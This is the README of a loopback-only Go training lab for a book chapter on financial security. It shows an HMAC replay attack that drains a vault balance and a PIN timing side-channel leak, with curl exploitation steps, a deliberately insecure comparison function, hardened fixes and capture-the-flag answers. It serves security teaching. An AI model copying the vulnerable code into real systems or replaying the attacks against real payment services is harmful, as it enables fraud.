# Part 3 Chapter 12: Security for Financial Systems — The Card Vault Range

A standalone, loopback-only Go security training lab accompanying Chapter 12: *Security for Financial Systems: The Card Vault*.

This range demonstrates two fundamental financial security vulnerabilities and their production mitigations:
1. **HMAC Signature Replay Attack**: Unsigned timestamps and nonces enable an attacker with a captured signed payout or transfer request to replay it repeatedly, draining the victim's vault balance below $0.
2. **PIN Verification Side-Channel Timing Leak**: Naive byte-by-byte or early-exit comparison leaks execution timing proportional to matching prefix bytes, allowing an attacker to determine the secret card PIN in linear time ($O(10 \cdot L)$ instead of $O(10^L)$).

---

## Quick Start

### Run the Range Server
```bash
cd range/part3-ch12-vault
go run ./cmd/range
# Listens on http://127.0.0.1:8612
```

### Run All Unit & Exploit Tests
```bash
go test -v .
```

### Run the Automated Exploit PoC
```bash
bash run.sh
```

---

## Lab Architecture & Endpoints

- **Port**: `8612` (Loopback only: `127.0.0.1:8612`)
- **Shared HMAC Secret**: `card_vault_secret_hmac_99182`
- **Card PIN**: `4829`
- **Initial Card Vault Balance**: `$1,000.00`

### Diagnostic & Administration Endpoints

| Endpoint | Method | Description |
| :--- | :--- | :--- |
| `/labs` | `GET` | Catalog of challenges, status, and diagnostic hints |
| `/reset` | `POST` | Resets vault balance to `$1,000.00` and clears nonce cache |
| `/verify` | `GET` | Validates captured flags via `?lab=<id>&flag=<flag>` |

### Challenge Endpoints

| Challenge | Vulnerable Endpoint (v0) | Hardened Endpoint (v1) | Mitigation |
| :--- | :--- | :--- | :--- |
| **HMAC Replay Attack** | `POST /v0/api/vault/transfer` | `POST /v1/api/vault/transfer` | Strict `X-Timestamp` (±30s window) + unique `X-Nonce` cache |
| **PIN Timing Leak** | `POST /v0/api/vault/verify-pin` | `POST /v1/api/vault/verify-pin` | Constant-time comparison (`subtle.ConstantTimeCompare`) |

---

## Challenge 1: HMAC Signature Replay Attack

### The Flaw (v0)
`POST /v0/api/vault/transfer` requires an HMAC signature in `X-Signature`, but the signature covers only the request body (`{"amount": 500.00, "recipient": "acc_meridian_4412"}`). Neither a timestamp nor a cryptographic nonce is included.

Because the signature remains perpetually valid for those exact bytes, an attacker observing a legitimate transfer over the network or in an egress proxy log can replay the exact same HTTP request repeatedly without knowing the HMAC secret. In addition, the vulnerable ledger lacks overdraft protection, allowing the card balance to drop below $0.

### Exploitation Steps (v0)
1. Generate the HMAC-SHA256 signature for the $500 transfer:
   ```bash
   SECRET="card_vault_secret_hmac_99182"
   BODY='{"amount":500.00,"recipient":"acc_meridian_4412"}'
   SIG=$(echo -n "${BODY}" | openssl dgst -sha256 -hmac "${SECRET}" | awk '{print $NF}')
   ```
2. Send the legitimate transfer (balance drops from $1,000.00 to $500.00):
   ```bash
   curl -s -X POST "http://127.0.0.1:8612/v0/api/vault/transfer" \
     -H "Content-Type: application/json" \
     -H "X-Signature: ${SIG}" \
     -d "${BODY}"
   ```
3. Replay the same signed request (balance drops to $0.00):
   ```bash
   curl -s -X POST "http://127.0.0.1:8612/v0/api/vault/transfer" \
     -H "Content-Type: application/json" \
     -H "X-Signature: ${SIG}" \
     -d "${BODY}"
   ```
4. Replay once more to drain the account below $0 (balance drops to -$500.00):
   ```bash
   curl -s -X POST "http://127.0.0.1:8612/v0/api/vault/transfer" \
     -H "Content-Type: application/json" \
     -H "X-Signature: ${SIG}" \
     -d "${BODY}"
   ```
   **Captured Flag**: `FLAG{replay_attack_unsigned_timestamp_drained_4012}`

### Hardened Defense (v1)
`POST /v1/api/vault/transfer` enforces:
1. `X-Timestamp`: Checked against server clock within a 30-second window (`|server_time - client_time| <= 30`).
2. `X-Nonce`: Recorded in an in-memory cache. If a nonce has already been seen, returns `409 Conflict: replay detected`.
3. Overdraft Guard: Rejects transactions when `requested_amount > current_balance`.

---

## Challenge 2: PIN Verification Side-Channel Timing Leak

### The Flaw (v0)
`POST /v0/api/vault/verify-pin` compares the submitted 4-digit PIN against the stored PIN (`4829`) character-by-character with early exit upon the first mismatch:

```go
func naiveComparePIN(submitted, realPIN string) bool {
    if len(submitted) != len(realPIN) {
        return false
    }
    for i := 0; i < len(submitted); i++ {
        if submitted[i] != realPIN[i] {
            return false
        }
        time.Sleep(15 * time.Millisecond) // Artificial amplifier for lab observability
    }
    return true
}
```

An attacker can measure the execution time of their guesses:
- `0000`: 0 characters match $\rightarrow \approx 0\text{ ms}$
- `4000`: 1 character matches ('4') $\rightarrow \approx 16\text{ ms}$
- `4800`: 2 characters match ('48') $\rightarrow \approx 32\text{ ms}$
- `4820`: 3 characters match ('482') $\rightarrow \approx 48\text{ ms}$
- `4829`: All 4 characters match ('4829') $\rightarrow \approx 64\text{ ms}$, **Success!**

### Exploitation Steps (v0)
Submit the resolved PIN `4829`:
```bash
curl -s -X POST "http://127.0.0.1:8612/v0/api/vault/verify-pin" \
  -H "Content-Type: application/json" \
  -d '{"pin":"4829"}'
```
**Captured Flag**: `FLAG{constant_time_comparison_timing_leak_7819}`

### Hardened Defense (v1)
`POST /v1/api/vault/verify-pin` uses `crypto/subtle.ConstantTimeCompare`:
```go
match := subtle.ConstantTimeCompare([]byte(pin), []byte(s.GetPIN())) == 1
```
All inputs (whether completely wrong or nearly right) execute in constant time ($\approx 0\text{ ms}$), completely mitigating the timing side channel.

---

## Captured Flags Reference

| Lab ID | Vulnerability | Captured Flag |
| :--- | :--- | :--- |
| `replay` | HMAC Replay Attack | `FLAG{replay_attack_unsigned_timestamp_drained_4012}` |
| `timing` | PIN Verification Timing Leak | `FLAG{constant_time_comparison_timing_leak_7819}` |

Verify both flags with:
```bash
curl -s "http://127.0.0.1:8612/verify?lab=replay&flag=FLAG{replay_attack_unsigned_timestamp_drained_4012}"
curl -s "http://127.0.0.1:8612/verify?lab=timing&flag=FLAG{constant_time_comparison_timing_leak_7819}"
```
